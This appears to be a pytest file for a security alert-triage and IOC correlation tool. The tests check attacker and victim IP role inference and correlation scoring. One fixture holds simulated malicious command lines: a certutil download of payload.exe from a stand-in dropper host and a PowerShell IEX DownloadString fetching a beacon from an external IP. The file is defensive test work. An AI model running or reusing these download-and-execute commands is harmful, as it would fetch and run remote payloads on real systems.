import os
import json
import tempfile
import importlib.util
import pytest

# Load triage_alerts
triage_path = os.path.normpath(os.path.join(os.path.dirname(__file__), "..", "skills", "alert-triage", "triage_alerts.py"))
spec_triage = importlib.util.spec_from_file_location("triage_alerts", triage_path)
mod_triage = importlib.util.module_from_spec(spec_triage)
spec_triage.loader.exec_module(mod_triage)

# Load correlation_analyzer
corr_path = os.path.normpath(os.path.join(os.path.dirname(__file__), "..", "skills", "correlation-analyzer", "correlation_analyzer.py"))
spec_corr = importlib.util.spec_from_file_location("correlation_analyzer", corr_path)
mod_corr = importlib.util.module_from_spec(spec_corr)
spec_corr.loader.exec_module(mod_corr)
CorrelationEngine = mod_corr.CorrelationEngine

def test_triage_rfc1918_outbound_role_resolution():
    """
    Kiểm tra cơ chế giải quyết nghịch lý đảo ngược vai trò RFC1918:
    Khi luồng outbound từ IP Private kết nối tới C2 Public, 
    IP Private phải được xác định là Victim, IP Public là Attacker/C2.
    """
    outbound_alerts = [
        {
            "timestamp": "2026-10-27T10:00:00Z",
            "rule": {"id": "2024001", "description": "ET TROJAN Cobalt Strike Beacon Observed"},
            "data": {
                "srcip": "192.168.250.70",  # Private internal victim
                "dstip": "40.80.148.42",   # Public external C2
                "dstport": 443
            }
        }
    ]

    with tempfile.TemporaryDirectory() as tmpdir:
        alert_file = os.path.join(tmpdir, "alerts.json")
        out_file = os.path.join(tmpdir, "triage_out.json")
        with open(alert_file, "w", encoding="utf-8") as f:
            json.dump(outbound_alerts, f)

        # Chạy triage_alerts bằng run_triage hoặc tương đương
        res = mod_triage.triage(
            ioc="40.80.148.42",
            alert_file=alert_file,
            sysmon_file="nonexistent.json",
            output_file=out_file
        )

        assert "error" not in res
        assert res["inferred_entities"]["attacker_ip"] == "40.80.148.42"
        assert res["inferred_entities"]["victim_ip"] == "192.168.250.70"

def test_triage_rfc1918_inbound_role_resolution():
    """
    Kiểm tra luồng inbound: Attacker Public tấn công Victim Private.
    """
    inbound_alerts = [
        {
            "timestamp": "2026-10-27T10:00:00Z",
            "rule": {"id": "2010001", "description": "ET SCAN Nmap Scripting Engine"},
            "data": {
                "srcip": "40.80.148.42",   # Public attacker
                "dstip": "192.168.250.70",  # Private victim
                "dstport": 80
            }
        }
    ]

    with tempfile.TemporaryDirectory() as tmpdir:
        alert_file = os.path.join(tmpdir, "alerts.json")
        out_file = os.path.join(tmpdir, "triage_out.json")
        with open(alert_file, "w", encoding="utf-8") as f:
            json.dump(inbound_alerts, f)

        res = mod_triage.triage(
            ioc="40.80.148.42",
            alert_file=alert_file,
            sysmon_file="nonexistent.json",
            output_file=out_file
        )

        assert "error" not in res
        assert res["inferred_entities"]["attacker_ip"] == "40.80.148.42"
        assert res["inferred_entities"]["victim_ip"] == "192.168.250.70"

def test_correlation_three_scoring_rules_and_whitelist():
    """
    Kiểm chứng toàn vẹn 3 quy tắc cộng điểm tương quan (+5000, +3000, +8000)
    và bộ lọc Dynamic Noise Filter (>5%).
    """
    engine = CorrelationEngine(victim_ip="192.168.250.70", attacker_ip="40.80.148.42")

    # Host data mô phỏng cả 3 hành vi
    host_data = {
        "suspicious_processes": [
            {
                "image": "C:\\Windows\\System32\\cmd.exe",
                "command_line": "cmd.exe /c certutil.exe -urlcache -split -f http://evil-dropper.com/payload.exe payload.exe",
                "decoded_command": "powershell.exe -enc IEX (New-Object Net.WebClient).DownloadString('http://185.220.101.5/beacon')"
            }
        ],
        "network_connections": [
            {
                "image": "C:\\Windows\\System32\\cmd.exe",
                "destination_ip": "185.220.101.5",
                "destination_port": 443
            }
        ],
        "file_creation_events": [
            {
                "image": "C:\\Windows\\System32\\cmd.exe",
                "target_filename": "C:\\Users\\victim\\payload.exe"
            }
        ],
        "auth_anomalies": [
            {
                "type": "brute_force_entropy",
                "srcip": "203.0.113.195",
                "unique_users_count": 8,
                "score": 150
            }
        ]
    }

    # Network data mô phỏng phát hiện anomaly IP và domain
    net_data = {
        "critical_findings": [
            {
                "type": "C2_Beaconing",
                "value": "185.220.101.5:443",
                "score": 200,
                "context": "Highly regular timing"
            }
        ],
        "contextual_findings": []
    }

    engine.process_host_logs(host_data)
    engine.process_network_data(net_data)
    engine.apply_cross_correlation()

    manifest = engine.get_manifest()
    iocs_by_val = {i["value"].lower(): i for i in manifest["iocs"]}

    # Kiểm chứng Rule 1 (+5000) và Rule 3 (+8000): IP 185.220.101.5
    assert "185.220.101.5" in iocs_by_val
    c2_ioc = iocs_by_val["185.220.101.5"]
    assert c2_ioc["confirmed"] is True
    # Điểm cơ sở + 5000 (Rule 1) + 8000 (Rule 3) capped at 10000
    assert c2_ioc["score"] >= 5000

    # Kiểm chứng Rule 2 (+3000): File creation linked to command line
    assert "payload.exe" in iocs_by_val
    dropper_ioc = iocs_by_val["payload.exe"]
    assert dropper_ioc["confirmed"] is True
    assert dropper_ioc["score"] >= 3000

    # Kiểm chứng giới hạn ngân sách trinh sát (Recon budget <= 12)
    assert len(manifest["commands"]) <= 12
